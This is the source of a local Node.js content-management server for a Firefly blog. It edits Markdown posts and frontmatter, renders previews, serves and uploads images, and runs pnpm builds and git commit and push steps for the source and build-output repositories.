import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createServer } from "node:http";
import { execFile, spawn } from "node:child_process";
import { copyFileSync, existsSync, mkdirSync, readFileSync, readdirSync, renameSync, statSync, unlinkSync, watch, writeFileSync } from "node:fs";
import { dirname, extname, join, normalize, relative, resolve } from "node:path";
import { promisify } from "node:util";
import { fileURLToPath } from "node:url";
import { marked } from "marked";
import markedKatex from "marked-katex-extension";
import "katex/dist/contrib/mhchem.mjs";

const execFileAsync = promisify(execFile);
const root = fileURLToPath(new URL(".", import.meta.url));
const publicDir = join(root, "public");
const vendorRoots = {
  "/vendor/geist/": join(root, "node_modules", "@fontsource-variable", "geist"),
  "/vendor/phosphor/": join(root, "node_modules", "@phosphor-icons", "web", "src"),
  "/vendor/katex/": join(root, "node_modules", "katex", "dist")
};
const dataDir = join(root, "data");
const dataFile = join(dataDir, "content.json");
const settingsFile = join(dataDir, "settings.json");
const port = Number(process.env.PORT || 8787);
marked.use(markedKatex({ throwOnError: false, nonStandard: true, strict: "ignore" }));
const artifactRemote = "https://github.com/HP-Patience/blog-firefly-dist.git";
const eventClients = new Set();
let projectWatcher = null;
let watcherTimer = null;

mkdirSync(dataDir, { recursive: true });
if (!existsSync(dataFile)) writeFileSync(dataFile, "[]\n", "utf8");
if (!existsSync(settingsFile)) writeFileSync(settingsFile, "{}\n", "utf8");

const readJson = (file, fallback) => {
  try { return JSON.parse(readFileSync(file, "utf8")); } catch { return fallback; }
};
const atomicWrite = (file, content, backup = true) => {
  if (backup && existsSync(file)) {
    const base = readSettings().projectPath;
    const backupFile = join(dataDir, "backups", base && file.startsWith(base) ? relative(base, file) : file.replace(/[:\\/]/g, "_"));
    mkdirSync(dirname(backupFile), { recursive: true });
    copyFileSync(file, `${backupFile}.bak`);
  }
  const temporary = `${file}.${process.pid}.tmp`;
  writeFileSync(temporary, content, "utf8");
  renameSync(temporary, file);
};
const writeJson = (file, value) => atomicWrite(file, `${JSON.stringify(value, null, 2)}\n`, false);
const readContent = () => readJson(dataFile, []);
const saveContent = (items) => writeJson(dataFile, items);
const readSettings = () => readJson(settingsFile, {});
const json = (res, status, payload) => {
  res.writeHead(status, { "Content-Type": "application/json; charset=utf-8", "Cache-Control": "no-store" });
  res.end(JSON.stringify(payload));
};
const body = async (req) => {
  let raw = "";
  for await (const chunk of req) raw += chunk;
  return raw ? JSON.parse(raw) : {};
};
const bufferBody = async (req) => { const chunks = []; for await (const chunk of req) chunks.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk)); return Buffer.concat(chunks); };
const slugify = (value) => value.trim().toLowerCase().replace(/[^\w\u4e00-\u9fff]+/g, "-").replace(/^-|-$/g, "") || "untitled";
const dateText = (value = new Date()) => {
  const date = new Date(value);
  const pad = (number) => String(number).padStart(2, "0");
  return `${date.getFullYear()}-${pad(date.getMonth() + 1)}-${pad(date.getDate())} ${pad(date.getHours())}:${pad(date.getMinutes())}:${pad(date.getSeconds())}`;
};
const emitChange = () => { for (const client of eventClients) client.write(`event: content-changed\ndata: ${Date.now()}\n\n`); };
const startProjectWatcher = () => {
  if (projectWatcher) { projectWatcher.close(); projectWatcher = null; }
  const base = projectPath();
  if (!base) return;
  migrateLegacyBackups(join(base, "src", "content"), base);
  try {
    projectWatcher = watch(join(base, "src", "content"), { recursive: true }, () => { clearTimeout(watcherTimer); watcherTimer = setTimeout(emitChange, 180); });
  } catch { projectWatcher = null; }
};

const validateProject = (projectPath) => {
  const resolved = resolve(String(projectPath || "").trim());
  if (!existsSync(join(resolved, "package.json")) || !existsSync(join(resolved, "src", "content", "posts"))) throw new Error("所选目录不是有效的 Firefly 项目");
  return resolved;
};
const projectPath = () => {
  const configured = readSettings().projectPath;
  if (!configured || !existsSync(configured)) return null;
  return configured;
};
const artifactPath = () => { const base = projectPath(); return base ? join(base, "dist") : null; };
const migrateLegacyBackups = (directory, base) => {
  if (!existsSync(directory)) return;
  for (const entry of readdirSync(directory, { withFileTypes: true })) {
    const path = join(directory, entry.name);
    if (entry.isDirectory()) migrateLegacyBackups(path, base);
    else if (entry.name.endsWith(".bak")) {
      const original = path.slice(0, -4);
      const backupFile = join(dataDir, "backups", relative(base, original));
      mkdirSync(dirname(backupFile), { recursive: true });
      copyFileSync(path, `${backupFile}.bak`);
      unlinkSync(path);
    }
  }
};
const ensureArtifactRepo = async () => {
  const directory = artifactPath();
  if (!directory || !existsSync(directory)) throw new Error("还没有构建产物，请先运行构建");
  if (!existsSync(join(directory, ".git"))) await run("git", ["init", "-b", "master"], directory);
  try { await run("git", ["remote", "set-url", "origin", artifactRemote], directory); } catch { await run("git", ["remote", "add", "origin", artifactRemote], directory); }
  return directory;
};
const walk = (directory, extensions, result = []) => {
  if (!existsSync(directory)) return result;
  for (const entry of readdirSync(directory, { withFileTypes: true })) {
    const path = join(directory, entry.name);
    if (entry.isDirectory()) walk(path, extensions, result);
    else if (extensions.includes(extname(entry.name).toLowerCase())) result.push(path);
  }
  return result;
};
const parseValue = (raw) => {
  const value = raw.trim();
  if (/^(true|false)$/i.test(value)) return value.toLowerCase() === "true";
  if (value.startsWith("[") && value.endsWith("]")) {
    try { return JSON.parse(value.replace(/'/g, '"')); } catch { return value; }
  }
  if ((value.startsWith('"') && value.endsWith('"')) || (value.startsWith("'") && value.endsWith("'"))) return value.slice(1, -1);
  return value;
};
const parseMarkdownSource = (source) => {
  const raw = String(source).replace(/^\uFEFF/, "");
  const match = raw.match(/^---\r?\n([\s\S]*?)\r?\n---\r?\n?([\s\S]*)$/);
  if (!match) return { meta: {}, content: raw, raw };
  const meta = {};
  for (const line of match[1].split(/\r?\n/)) {
    const separator = line.indexOf(":");
    if (separator > 0) meta[line.slice(0, separator).trim()] = parseValue(line.slice(separator + 1));
  }
  return { meta, content: match[2].replace(/^\r?\n/, ""), raw };
};
const parseMarkdown = (file) => parseMarkdownSource(readFileSync(file, "utf8"));
const yamlValue = (value, key) => {
  if (Array.isArray(value)) return JSON.stringify(value);
  if (typeof value === "boolean" || typeof value === "number") return String(value);
  if (key === "published" && /^\d{4}-\d{2}-\d{2}(?:[ T]\d{2}:\d{2}:\d{2})?$/.test(String(value))) return String(value);
  return JSON.stringify(String(value ?? ""));
};
const markdownText = (meta, content) => `---\n${Object.entries(meta).filter(([, value]) => value !== undefined && value !== null && value !== "").map(([key, value]) => `${key}: ${yamlValue(value, key)}`).join("\n")}\n---\n\n${content.trim()}\n`;
const dynamicMetadata = (item) => {
  const metadata = item.metadata || item.frontmatter || {};
  const location = String(item.location || metadata.location || "").trim();
  return { published: metadata.published || dateText(item.createdAt || new Date()), pinned: Boolean(metadata.pinned), ...(location ? { location } : {}) };
};
const hydrateLocalItem = (item) => item.type === "dynamic" ? { ...item, metadata: dynamicMetadata(item), raw: markdownText(dynamicMetadata(item), item.content) } : item;
const replaceFrontmatter = (raw, updates, content) => {
  const match = raw.match(/^(---\r?\n)([\s\S]*?)(\r?\n---\r?\n?)([\s\S]*)$/);
  if (!match) return markdownText(updates, content);
  const lines = match[2].split(/\r?\n/);
  const seen = new Set();
  const output = lines.map((line) => {
    const separator = line.indexOf(":");
    if (separator < 1) return line;
    const key = line.slice(0, separator).trim();
    if (!(key in updates)) return line;
    seen.add(key);
    return `${line.slice(0, separator + 1)} ${yamlValue(updates[key], key)}`;
  });
  for (const [key, value] of Object.entries(updates)) if (!seen.has(key) && value !== undefined && value !== null && value !== "") output.push(`${key}: ${yamlValue(value, key)}`);
  return `${match[1]}${output.join("\n")}${match[3]}\n${content.trim()}\n`;
};
const plainMarkdown = (content) => content
  .replace(/!\[[^\]]*\]\([^)]*\)/g, " ")
  .replace(/\[([^\]]+)\]\([^)]*\)/g, "$1")
  .replace(/https?:\/\/\S+/g, " ")
  .replace(/[#>*_`~]/g, " ")
  .replace(/\s+/g, " ")
  .trim();
const projectId = (file, base) => `project-${Buffer.from(relative(base, file)).toString("base64url")}`;

const scanProject = () => {
  const base = projectPath();
  if (!base) return { path: null, items: [], resources: 0 };
  const postsDir = join(base, "src", "content", "posts");
  const dynamicsDir = join(base, "src", "content", "dynamic");
  const files = [...walk(postsDir, [".md", ".mdx"]), ...walk(dynamicsDir, [".md"])];
  const items = files.map((file) => {
    const { meta, content, raw } = parseMarkdown(file);
    const type = file.startsWith(dynamicsDir) ? "dynamic" : "article";
    const stats = statSync(file);
    const published = String(meta.published || stats.birthtime.toISOString());
    const plainText = plainMarkdown(content);
    return {
      id: projectId(file, base), type,
      title: type === "dynamic" ? plainText.slice(0, 34) || "无文字动态" : String(meta.title || "未命名文章"),
      slug: relative(type === "dynamic" ? dynamicsDir : postsDir, file).replace(/\\/g, "/").replace(/\.(md|mdx)$/i, "").replace(/\/index$/, ""),
      description: String(meta.description || (type === "dynamic" ? plainText : "")), category: String(meta.category || ""), tags: Array.isArray(meta.tags) ? meta.tags : [], content,
      status: type === "article" && meta.draft === true ? "draft" : "published",
      publishedAt: published, createdAt: stats.birthtime.toISOString(), updatedAt: stats.mtime.toISOString(), sourcePath: file, frontmatter: meta, raw
    };
  });
  const resources = walk(postsDir, [".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".avif"]).length + walk(join(base, "public"), [".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".avif"]).length;
  return { path: base, items, resources };
};
const writeProjectItem = (item, input, status) => {
  const meta = { ...item.frontmatter };
  Object.assign(meta, input.metadata || {});
  if (item.type === "article") Object.assign(meta, { title: input.title.trim(), published: meta.published || dateText(), draft: status !== "published", description: input.description?.trim() || "", tags: input.tags || [], category: input.category?.trim() || "" });
  else Object.assign(meta, { published: meta.published || dateText(), pinned: meta.pinned || false, location: input.location?.trim() || meta.location || "" });
  atomicWrite(item.sourcePath, replaceFrontmatter(item.raw || readFileSync(item.sourcePath, "utf8"), meta, input.content));
  emitChange();
};
const createProjectItem = (input, status) => {
  const base = projectPath();
  if (!base || (input.type === "dynamic" && status === "draft")) return null;
  const now = new Date();
  const directory = join(base, "src", "content", input.type === "dynamic" ? "dynamic" : "posts");
  mkdirSync(directory, { recursive: true });
  const filename = input.type === "dynamic" ? `${dateText(now).replace(/[-: ]/g, "").replace(/^(\d{8})(\d{6})$/, "$1-$2")}.md` : `${slugify(input.slug || input.title)}.md`;
  const file = join(directory, filename);
  if (existsSync(file)) throw new Error("同名内容已经存在，请修改标题后重试");
  const meta = input.type === "dynamic" ? { published: input.metadata?.published || dateText(now), pinned: Boolean(input.metadata?.pinned), location: input.location?.trim() || "" } : { title: input.title.trim(), published: input.metadata?.published || dateText(now).slice(0, 10), updated: input.metadata?.updated || "", draft: status !== "published", description: input.description?.trim() || "", tags: input.tags || [], category: input.category?.trim() || "", author: input.metadata?.author || "", image: input.metadata?.image || "", sourceLink: input.metadata?.sourceLink || "", pinned: Boolean(input.metadata?.pinned), comment: input.metadata?.comment !== false };
  writeFileSync(file, markdownText(meta, input.content), "utf8");
  return scanProject().items.find((item) => item.sourcePath === file);
};
const renderContent = (content, sourcePath = null) => {
  let html = marked.parse(content, { gfm: true, breaks: true });
  if (sourcePath) html = html.replace(/(src|href)="(?!https?:\/\/|data:|#|\/)([^"]+)"/g, (_, attribute, asset) => { let decodedAsset = asset; try { decodedAsset = decodeURIComponent(asset); } catch {} return `${attribute}="/api/project/resource?file=${encodeURIComponent(sourcePath)}&asset=${encodeURIComponent(decodedAsset)}"`; });
  return html;
};
const run = async (command, args, cwd) => {
  const result = await execFileAsync(command, args, { cwd, windowsHide: true, maxBuffer: 4 * 1024 * 1024 });
  return { output: `${result.stdout || ""}${result.stderr || ""}` };
};
const pushCurrentBranch = async (cwd) => {
  const branch = (await run("git", ["branch", "--show-current"], cwd)).output.trim();
  if (!branch) throw new Error("当前仓库处于 detached HEAD，无法自动推送");
  try {
    await run("git", ["rev-parse", "--abbrev-ref", "--symbolic-full-name", "@{u}"], cwd);
    return run("git", ["push"], cwd);
  } catch {
    const remotes = (await run("git", ["remote"], cwd)).output.split(/\r?\n/).map((remote) => remote.trim()).filter(Boolean);
    if (!remotes.length) throw new Error("当前仓库没有配置远程仓库");
    const remote = remotes.includes("origin") ? "origin" : remotes[0];
    return run("git", ["push", "--set-upstream", remote, branch], cwd);
  }
};
const pushArtifactBranch = async (cwd) => {
  const branch = (await run("git", ["branch", "--show-current"], cwd)).output.trim() || "master";
  try {
    await run("git", ["fetch", "origin", branch], cwd);
    return run("git", ["push", "--force-with-lease", "--set-upstream", "origin", branch], cwd);
  } catch {
    return run("git", ["push", "--set-upstream", "origin", branch], cwd);
  }
};
const runPnpm = (args, cwd) => process.platform === "win32" ? run(process.env.ComSpec || "cmd.exe", ["/d", "/s", "/c", `pnpm ${args.join(" ")}`], cwd) : run("pnpm", args, cwd);
const stripAnsi = (value) => String(value).replace(/[\u001B\u009B][[\]()#;?]*(?:(?:(?:[a-zA-Z\d]*(?:;[-a-zA-Z\d\/#&.:=?%@~_]+)*)?\u0007)|(?:(?:\d{1,4}(?:;\d{0,4})*)?[\dA-PR-TZcf-nq-uy=><~]))/g, "");
const streamEvent = (res, event) => res.write(`${JSON.stringify(event)}\n`);
const runStreaming = (command, args, cwd, res) => new Promise((resolve) => {
  const child = spawn(command, args, { cwd, windowsHide: true });
  child.stdout.on("data", (chunk) => streamEvent(res, { type: "output", data: stripAnsi(chunk) }));
  child.stderr.on("data", (chunk) => streamEvent(res, { type: "output", data: stripAnsi(chunk) }));
  child.on("error", (error) => { streamEvent(res, { type: "output", data: `${error.message}\n` }); resolve(1); });
  child.on("close", (code) => resolve(code ?? 1));
});
const streamPnpm = (args, cwd, res) => process.platform === "win32" ? runStreaming(process.env.ComSpec || "cmd.exe", ["/d", "/s", "/c", `pnpm ${args.join(" ")}`], cwd, res) : runStreaming("pnpm", args, cwd, res);
const streamSourcePush = async (cwd, res) => {
  const branch = (await run("git", ["branch", "--show-current"], cwd)).output.trim();
  if (!branch) throw new Error("当前仓库处于 detached HEAD，无法推送");
  try {
    await run("git", ["rev-parse", "--abbrev-ref", "--symbolic-full-name", "@{u}"], cwd);
    return runStreaming("git", ["push"], cwd, res);
  } catch {
    const remotes = (await run("git", ["remote"], cwd)).output.split(/\r?\n/).map((remote) => remote.trim()).filter(Boolean);
    if (!remotes.length) throw new Error("当前仓库没有配置远程仓库");
    const remote = remotes.includes("origin") ? "origin" : remotes[0];
    streamEvent(res, { type: "output", data: `首次推送：绑定 ${branch} -> ${remote}/${branch}\n` });
    return runStreaming("git", ["push", "--set-upstream", remote, branch], cwd, res);
  }
};
const streamArtifactPush = async (cwd, res) => {
  const branch = (await run("git", ["branch", "--show-current"], cwd)).output.trim() || "master";
  streamEvent(res, { type: "output", data: `获取 origin/${branch}...\n` });
  const fetchCode = await runStreaming("git", ["fetch", "origin", branch], cwd, res);
  return fetchCode === 0
    ? runStreaming("git", ["push", "--force-with-lease", "--set-upstream", "origin", branch], cwd, res)
    : runStreaming("git", ["push", "--set-upstream", "origin", branch], cwd, res);
};

const api = async (req, res, pathname, url) => {
  if (pathname === "/api/stream" && req.method === "POST") {
    const input = await body(req);
    const base = projectPath();
    if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    res.writeHead(200, { "Content-Type": "application/x-ndjson; charset=utf-8", "Cache-Control": "no-store", "X-Content-Type-Options": "nosniff" });
    try {
      let code = 1;
      if (input.action === "source-status") code = await runStreaming("git", ["-c", "core.quotePath=false", "status", "--short"], base, res);
      else if (input.action === "source-add") code = await runStreaming("git", ["add", "-A"], base, res);
      else if (input.action === "source-commit") code = await runStreaming("git", ["commit", "-m", String(input.message || "content: update from Firefly studio")], base, res);
      else if (input.action === "source-push") code = await streamSourcePush(base, res);
      else {
        const directory = await ensureArtifactRepo();
        if (input.action === "artifact-status") code = await runStreaming("git", ["-c", "core.quotePath=false", "status", "--short"], directory, res);
        else if (input.action === "artifact-add") code = await runStreaming("git", ["add", "-A"], directory, res);
        else if (input.action === "artifact-commit") code = await runStreaming("git", ["commit", "-m", String(input.message || `deploy: ${dateText().replace(/[: ]/g, "-")}`)], directory, res);
        else if (input.action === "artifact-push") code = await streamArtifactPush(directory, res);
        else if (input.action === "artifact-check") code = await streamPnpm(["check"], base, res);
        else if (input.action === "artifact-build") code = await streamPnpm(["build"], base, res);
        else throw new Error("不支持的流式操作");
      }
      streamEvent(res, { type: "done", ok: code === 0, code });
    } catch (error) {
      streamEvent(res, { type: "output", data: `${error.message || "命令执行失败"}\n` });
      streamEvent(res, { type: "done", ok: false, code: 1 });
    }
    res.end();
    return;
  }
  if (pathname === "/api/events" && req.method === "GET") {
    res.writeHead(200, { "Content-Type": "text/event-stream; charset=utf-8", "Cache-Control": "no-cache", Connection: "keep-alive" });
    res.write("event: connected\ndata: ok\n\n"); eventClients.add(res); req.on("close", () => eventClients.delete(res)); return;
  }
  if (pathname === "/api/markdown" && req.method === "POST") {
    const input = await body(req); return json(res, 200, { html: renderContent(String(input.content || ""), input.sourcePath || null) });
  }
  if (pathname === "/api/project/resource" && req.method === "GET") {
    const base = projectPath();
    const source = resolve(String(url.searchParams.get("file") || ""));
    const asset = resolve(join(source ? source.replace(/[^\\/]+$/, "") : base, String(url.searchParams.get("asset") || "")));
    const allowed = [".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".avif"].includes(extname(asset).toLowerCase());
    if (!base || !source.startsWith(base) || !asset.startsWith(base) || !allowed || !existsSync(asset)) return json(res, 404, { error: "资源不存在" });
    const types = { ".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg", ".gif": "image/gif", ".webp": "image/webp", ".svg": "image/svg+xml", ".avif": "image/avif" };
    res.writeHead(200, { "Content-Type": types[extname(asset).toLowerCase()], "Cache-Control": "no-store" });
    res.end(readFileSync(asset));
    return;
  }
  if (pathname === "/api/project" && req.method === "GET") {
    const project = scanProject();
    return json(res, 200, { path: project.path, articles: project.items.filter((item) => item.type === "article").length, dynamics: project.items.filter((item) => item.type === "dynamic").length, resources: project.resources });
  }
  if (pathname === "/api/project/connect" && req.method === "POST") {
    const input = await body(req);
    const path = validateProject(input.path);
    writeJson(settingsFile, { projectPath: path });
    startProjectWatcher();
    return json(res, 200, { path });
  }
  if (pathname === "/api/project/select" && req.method === "POST") {
    const initial = projectPath() || root;
    const script = `Add-Type -AssemblyName System.Windows.Forms; $d = New-Object System.Windows.Forms.FolderBrowserDialog; $d.Description = '选择 Firefly 项目文件夹'; $d.SelectedPath = '${initial.replace(/'/g, "''")}'; if ($d.ShowDialog() -eq 'OK') { [Console]::OutputEncoding = [Text.Encoding]::UTF8; Write-Output $d.SelectedPath }`;
    const { stdout } = await execFileAsync("powershell.exe", ["-NoProfile", "-STA", "-Command", script], { windowsHide: true });
    if (!stdout.trim()) return json(res, 200, { cancelled: true });
    const path = validateProject(stdout.trim());
    writeJson(settingsFile, { projectPath: path });
    startProjectWatcher();
    return json(res, 200, { path });
  }
  if (pathname === "/api/project/build" && req.method === "POST") {
    const base = projectPath(); if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    try { const check = await runPnpm(["check"], base); const build = await runPnpm(["build"], base); return json(res, 200, { ok: true, check: check.output, build: build.output }); } catch (error) { return json(res, 400, { ok: false, error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/status" && req.method === "GET") {
    const base = projectPath(); if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    try { const result = await run("git", ["-c", "core.quotePath=false", "status", "--short"], base); result.output = result.output.split(/\r?\n/).filter((line) => !line.trim().endsWith(".bak") && !line.includes(".playwright-mcp/")).join("\n").trim(); return json(res, 200, result); } catch (error) { return json(res, 400, { error: error.message }); }
  }
  if (pathname === "/api/git/add" && req.method === "POST") {
    const base = projectPath(); if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    try { const result = await run("git", ["add", "-A"], base); return json(res, 200, { ok: true, ...result }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/remote/add" && req.method === "POST") {
    const input = await body(req); const alias = String(input.alias || "origin").trim(); const remote = String(input.url || "").trim();
    if (!/^[\w.-]+$/.test(alias) || !/^https:\/\//i.test(remote)) return json(res, 400, { error: "请输入有效的远程别名和 HTTPS 仓库地址" });
    try { const directory = input.target === "artifact" ? await ensureArtifactRepo() : projectPath(); if (!directory) return json(res, 400, { error: "请先连接 Firefly 项目" }); const result = await run("git", ["remote", "add", alias, remote], directory); return json(res, 200, { ok: true, ...result, directory }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/remote/test" && req.method === "POST") {
    const input = await body(req);
    try { const directory = input.target === "artifact" ? await ensureArtifactRepo() : projectPath(); if (!directory) return json(res, 400, { error: "请先连接 Firefly 项目" }); const result = await run("git", ["-c", "core.quotePath=false", "remote", "-v"], directory); return json(res, 200, { ok: true, ...result, directory }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/remote/upstream" && req.method === "POST") {
    const input = await body(req); const alias = String(input.alias || "origin").trim();
    if (!/^[\w.-]+$/.test(alias)) return json(res, 400, { error: "请输入有效的远程仓库别名" });
    try {
      const directory = input.target === "artifact" ? await ensureArtifactRepo() : projectPath();
      if (!directory) return json(res, 400, { error: "请先连接 Firefly 项目" });
      const branch = (await run("git", ["branch", "--show-current"], directory)).output.trim();
      if (!branch) return json(res, 400, { error: "当前仓库处于 detached HEAD，无法绑定上游分支" });
      const remotes = (await run("git", ["remote"], directory)).output.split(/\r?\n/).map((remote) => remote.trim()).filter(Boolean);
      if (!remotes.includes(alias)) return json(res, 400, { error: `远程仓库别名 ${alias} 不存在，请先执行 git remote add` });
      const result = await run("git", ["push", "--set-upstream", alias, branch], directory);
      return json(res, 200, { ok: true, ...result, branch, alias, directory });
    } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/artifact-status" && req.method === "GET") {
    try { const directory = await ensureArtifactRepo(); const result = await run("git", ["-c", "core.quotePath=false", "status", "--short"], directory); return json(res, 200, { ...result, repository: artifactRemote, directory }); } catch (error) { return json(res, 400, { error: error.message }); }
  }
  if (pathname === "/api/git/artifact-add" && req.method === "POST") {
    try { const directory = await ensureArtifactRepo(); const result = await run("git", ["add", "-A"], directory); return json(res, 200, { ok: true, ...result, repository: artifactRemote }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/commit" && req.method === "POST") {
    const base = projectPath(); if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    const input = await body(req); try { const result = await run("git", ["commit", "-m", String(input.message || "content: update from Firefly studio")], base); return json(res, 200, { ok: true, ...result }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/push" && req.method === "POST") {
    const base = projectPath(); if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    try { return json(res, 200, { ok: true, ...(await pushCurrentBranch(base)) }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/artifact-commit" && req.method === "POST") {
    try { const directory = await ensureArtifactRepo(); const input = await body(req); const result = await run("git", ["commit", "-m", String(input.message || `deploy: ${dateText().replace(/[: ]/g, "-")}`)], directory); return json(res, 200, { ok: true, ...result, repository: artifactRemote }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/git/artifact-push" && req.method === "POST") {
    try { const directory = await ensureArtifactRepo(); const result = await pushArtifactBranch(directory); return json(res, 200, { ok: true, ...result, repository: artifactRemote }); } catch (error) { return json(res, 400, { error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/project/deploy" && req.method === "POST") {
    const base = projectPath(); if (!base) return json(res, 400, { error: "请先连接 Firefly 项目" });
    try {
      const build = await runPnpm(["build"], base);
      const directory = await ensureArtifactRepo();
      const status = await run("git", ["status", "--short"], directory);
      if (status.output.trim()) { await run("git", ["add", "-A"], directory); await run("git", ["commit", "-m", `deploy: ${dateText().replace(/[: ]/g, "-")}`], directory); }
      const push = await pushArtifactBranch(directory);
      return json(res, 200, { ok: true, repository: artifactRemote, build: build.output, push: push.output });
    } catch (error) { return json(res, 400, { ok: false, error: error.message, output: error.stdout || error.stderr || "" }); }
  }
  if (pathname === "/api/project/upload" && req.method === "POST") {
    const base = projectPath(); const type = String(req.headers["content-type"] || ""); const boundary = type.match(/boundary=(?:"([^"]+)"|([^;]+))/i)?.[1] || type.match(/boundary=(?:"([^"]+)"|([^;]+))/i)?.[2];
    if (!base || !boundary) return json(res, 400, { error: "请先连接项目，并选择图片文件" });
    const buffer = await bufferBody(req); const marker = Buffer.from(`--${boundary}`); const parts = []; let cursor = 0;
    while ((cursor = buffer.indexOf(marker, cursor)) >= 0) { const next = buffer.indexOf(marker, cursor + marker.length); if (next < 0) break; parts.push(buffer.subarray(cursor + marker.length, next)); cursor = next; }
    let sourcePath = ""; let fileName = ""; let fileData = null;
    for (const part of parts) { const split = part.indexOf(Buffer.from("\r\n\r\n")); if (split < 0) continue; const headers = part.subarray(0, split).toString("utf8"); const data = part.subarray(split + 4, part.length - 2); const name = headers.match(/name="([^"]+)"/i)?.[1]; const filename = headers.match(/filename="([^"]*)"/i)?.[1]; if (name === "sourcePath") sourcePath = data.toString("utf8"); if (filename) { fileName = filename; fileData = data; } }
    if (!fileData || !sourcePath.startsWith(base)) return json(res, 400, { error: "上传内容无效" });
    const safeName = fileName.replace(/[^\w\-.\u4e00-\u9fff ]/g, "_"); const targetDir = join(sourcePath.replace(/[^\\/]+$/, ""), "assets"); mkdirSync(targetDir, { recursive: true }); const target = join(targetDir, safeName); atomicWrite(target, fileData, false); emitChange();
    return json(res, 201, { name: safeName, path: `./assets/${safeName}` });
  }
  if (pathname === "/api/project/open-external" && req.method === "POST") {
    const input = await body(req); const base = projectPath(); const file = resolve(String(input.sourcePath || ""));
    if (!base || !file.startsWith(base) || !existsSync(file)) return json(res, 400, { error: "源文件不存在" });
    try { if (process.platform === "win32") await run("cmd.exe", ["/c", "start", "", file], base); else await run("xdg-open", [file], base); return json(res, 200, { ok: true }); } catch (error) { return json(res, 400, { error: error.message }); }
  }
  if (pathname === "/api/content" && req.method === "GET") {
    const items = [...scanProject().items, ...readContent().map(hydrateLocalItem)].sort((a, b) => new Date(b.updatedAt) - new Date(a.updatedAt));
    return json(res, 200, items);
  }
  if (pathname === "/api/content" && req.method === "POST") {
    const input = await body(req);
    if ((!input.title?.trim() && input.type !== "dynamic") || !input.content?.trim()) return json(res, 400, { error: input.type === "dynamic" ? "动态正文不能为空" : "标题和正文不能为空" });
    const status = input.status === "published" ? "published" : "draft";
    const projectItem = createProjectItem(input, status);
    if (projectItem) return json(res, 201, projectItem);
    const now = new Date().toISOString();
    const title = input.title?.trim() || `动态 ${now.slice(0, 10)}`;
    const type = input.type === "dynamic" ? "dynamic" : "article";
    const location = String(input.location || "").trim();
    const metadata = type === "dynamic" ? { published: input.metadata?.published || dateText(now), pinned: Boolean(input.metadata?.pinned), ...(location ? { location } : {}) } : (input.metadata || {});
    const item = { id: crypto.randomUUID(), type, title, slug: slugify(input.slug || title), description: String(input.description || "").trim(), category: String(input.category || "").trim(), tags: Array.isArray(input.tags) ? input.tags.filter(Boolean) : [], location, metadata, content: input.content, status, publishedAt: status === "published" ? now : null, createdAt: now, updatedAt: now };
    const items = readContent(); items.push(item); saveContent(items);
    return json(res, 201, item);
  }

  const match = pathname.match(/^\/api\/content\/([^/]+)(?:\/(publish|unpublish))?$/);
  if (!match) return json(res, 404, { error: "接口不存在" });
  const [, id, action] = match;
  const projectItem = scanProject().items.find((item) => item.id === id);
  if (!action && req.method === "GET") {
    const found = projectItem || readContent().find((item) => item.id === id);
    return found ? json(res, 200, projectItem ? found : hydrateLocalItem(found)) : json(res, 404, { error: "内容不存在" });
  }
  if (projectItem) {
    if (action && req.method === "POST") {
      if (projectItem.type === "dynamic" && action === "unpublish") {
        const now = new Date().toISOString();
        const items = readContent();
        const draft = { id: crypto.randomUUID(), type: "dynamic", title: projectItem.title, slug: projectItem.slug, description: projectItem.description, category: "", tags: [], location: String(projectItem.frontmatter?.location || ""), metadata: projectItem.frontmatter || {}, content: projectItem.content, status: "draft", publishedAt: null, createdAt: projectItem.createdAt || now, updatedAt: now };
        items.push(draft);
        saveContent(items);
        try { unlinkSync(projectItem.sourcePath); } catch (error) { items.pop(); saveContent(items); throw error; }
        emitChange();
        return json(res, 200, draft);
      }
      writeProjectItem(projectItem, projectItem, action === "publish" ? "published" : "draft");
      return json(res, 200, scanProject().items.find((item) => item.id === id));
    }
    if (!action && req.method === "PUT") {
      const input = await body(req);
      if (!input.rawDocument && ((!input.title?.trim() && input.type !== "dynamic") || !input.content?.trim())) return json(res, 400, { error: "标题或正文不能为空" });
      if (input.rawDocument) {
        const rawMatch = String(input.rawDocument).match(/^---\r?\n([\s\S]*?)\r?\n---\r?\n?([\s\S]*)$/);
        if (!rawMatch) return json(res, 400, { error: "Markdown frontmatter 格式不正确" });
        const metadata = {};
        for (const line of rawMatch[1].split(/\r?\n/)) { const separator = line.indexOf(":"); if (separator > 0) metadata[line.slice(0, separator).trim()] = parseValue(line.slice(separator + 1)); }
        const content = rawMatch[2].replace(/^\r?\n/, "");
        const title = String(metadata.title || projectItem.title || "未命名文章");
        const status = projectItem.type === "article" && metadata.draft === true ? "draft" : "published";
        writeProjectItem(projectItem, { ...input, title, content, description: metadata.description || "", category: metadata.category || "", tags: Array.isArray(metadata.tags) ? metadata.tags : [], location: metadata.location || "", metadata }, status);
